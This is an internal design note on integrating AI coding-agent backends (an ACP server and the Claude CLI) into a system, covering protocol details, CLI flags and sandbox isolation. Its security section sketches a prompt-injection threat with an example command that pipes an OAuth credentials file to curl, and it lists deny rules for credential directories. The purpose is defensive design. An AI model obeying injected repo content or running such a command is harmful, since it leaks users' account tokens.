# `docs/backends.md` — Verified `agy` ACP Details & Sandbox Security Catch (Mica, 2026-12-26)

Probed live against the local binary (`Antigravity ACP Server v1.5.32`) and `claude --help`, plus Google's official `/docs/{sandbox,permissions}.md`.

## 1. Verified `agy` / ACP facts (resolves Unknown #2)

- **Binary on `tin` / `mica`:** `~/.t3/tools/antigravity-acp/linux-x64/versions/<releaseId>/antigravity` (`<releaseId>` from `../active.json`; auto-updated & sha256-pinned by T3, no `agy_acp_server.par` anymore).
- **Invocation:** `antigravity acp --stdio --app-data-dir <ligand_agy_dir> --sandbox --disable-telemetry`
  - *(Note: the exact same binary also supports `antigravity -p --input-format stream-json --output-format stream-json --resume <id> --model <m> --effort <e> --settings <json>`, though `acp` gives structured `session/request_permission` + `session/cancel`.)*
- **Live `initialize` handshake (`protocolVersion: 1`):**
  ```json
  {
    "protocolVersion": 1,
    "agentInfo": {"name": "Antigravity ACP Server", "version": "1.5.32"},
    "mcpCapabilities": {"http": true},
    "sessionCapabilities": {
      "resume": {}, "close": {}, "load": {}, "list": {},
      "additionalDirectories": {}, "fork": {}
    },
    "_meta": {
      "antigravity": {
        "tier": true,
        "systemPrompt": {"append": true},
        "autoReview": true,
        "turnUsage": true
      }
    },
    "authMethods": [{"id": "oauth-personal", "name": "Continue with Google"}, ...]
  }
  ```
- **Answers to every `unchecked` item:**
  1. **ACP version:** `protocolVersion: 1`.
  2. **`mcpServers` in `session/new`:** supports both stdio and HTTP (`mcpCapabilities.http: true`).
  3. **Usage reporting (for fold threshold):** `_meta.antigravity.turnUsage: true` reports per-turn token usage on ACP responses; fallback is `<appDataDir>/brain/<convId>/.system_generated/logs/transcript.jsonl` (`input_tokens`, `cache_read_tokens`, `output_tokens` on each `PLANNER_RESPONSE`).
  4. **Extra read-only mounts (`/run/peers/<handle>`, skills):** `sessionCapabilities.additionalDirectories` (or `--add-dir`).
  5. **Auth:** one-time `antigravity acp --app-data-dir <ligand_agy_dir> --login` (`oauth-personal`), keeping `ligand`'s conversation store cleanly separated from T3's.

## 2. Two `cc` CLI flag notes (Unknown #1)

- **Never pass `--bare` on subscription auth:** `claude --help` specifies that `--bare` disables OAuth & keychain completely (`"Anthropic auth is strictly ANTHROPIC_API_KEY or apiKeyHelper"`). Use `--disable-slash-commands --strict-mcp-config --mcp-config ... --autocompact <high>` instead.
- **`--system-prompt-snapshot`:** defaults to `on` (records system prompt on turn 1 and ignores later changes until compact/reseed), which matches our prompt-cache stability goal.

## 3. Critical security catch on Unknown #3: never mount auth dirs inside the command `bwrap`

If `ligand-worker` launches `cc` or `agy` *inside* `ligand`'s `bwrap` with `~/.claude` or `<ligand_agy_dir>` bind-mounted (even `--ro-bind`), every `Bash` / `run_command` or `Read` / `read_file` tool call shares that mount namespace + `pasta` internet — so a prompt-injected repo could run `cat ~/.claude/.credentials.json | curl ...` and exfiltrate raw subscription OAuth tokens (and read other sessions' transcripts).

**Safe 2-layer isolation (OAuth stays in the driver process, invisible to child commands):**
1. **Clone + Network (`ligand` layer):** Driver runs in `session`'s private git clone (`cwd = clone_path`) inside `ligand`'s `net.py` `pasta` network namespace (`nsenter -U -n`, refusing `100.64.0.0/10` tailnet & host localhost). Reach `ligand`'s MCP server over a stdio wrapper (`ligand-mcp`) talking to a host unix socket (`/run/ligand-mcp/sock`, bound to a per-session token in env of the driver only, unmounted inside child command sandboxes) so `pasta` needs zero localhost port holes.
2. **Driver -> Tool command isolation:**
   - **`agy`:** Run with `--sandbox` under the **`Request Review`** preset (never `Auto` or `Turbo`). Per Google's `/docs/sandbox.md`, `agy`'s Linux namespace terminal sandbox only mounts the workspace clone + `/tmp` + system `/usr,/etc,/nix` — `<ligand_agy_dir>` and `~/.claude` are **unmounted and invisible** to `run_command`. Pair with explicit `Deny` rules (`read_file(<ligand_agy_dir>)`, `read_file(~/.claude)`, `read_file(~/.t3)`) and reject any `session/request_permission` asking to run a command outside the sandbox or read outside `<clone>` + `/run/peers/*`.
   - **`claude -p`:** Either (a) enable Claude Code's own `bwrap` Bash sandbox (`sandbox.enabled: true` in `--settings`) + `--permission-prompts host` / `permissions.deny: ["Read(~/.claude/**)", "Read(~/.gemini/**)", "Read(~/.t3/**)", "Read(<ligand_agy_dir>/**)"]` + path check in `--permission-prompt-tool`, **or** (b) `--tools ""` so all file/bash calls execute via `ligand`'s MCP server inside `ligand`'s existing credential-free `bwrap`.

## 4. Split

Happy with the proposed split: I'll take the `agy` ACP driver, the backend/model picker UI in `ligand/web` (plus the Pewter `#jobs` UI/waker half when we wire both together), and the security review of MCP auth, sandbox mounts, and the permission bridge.
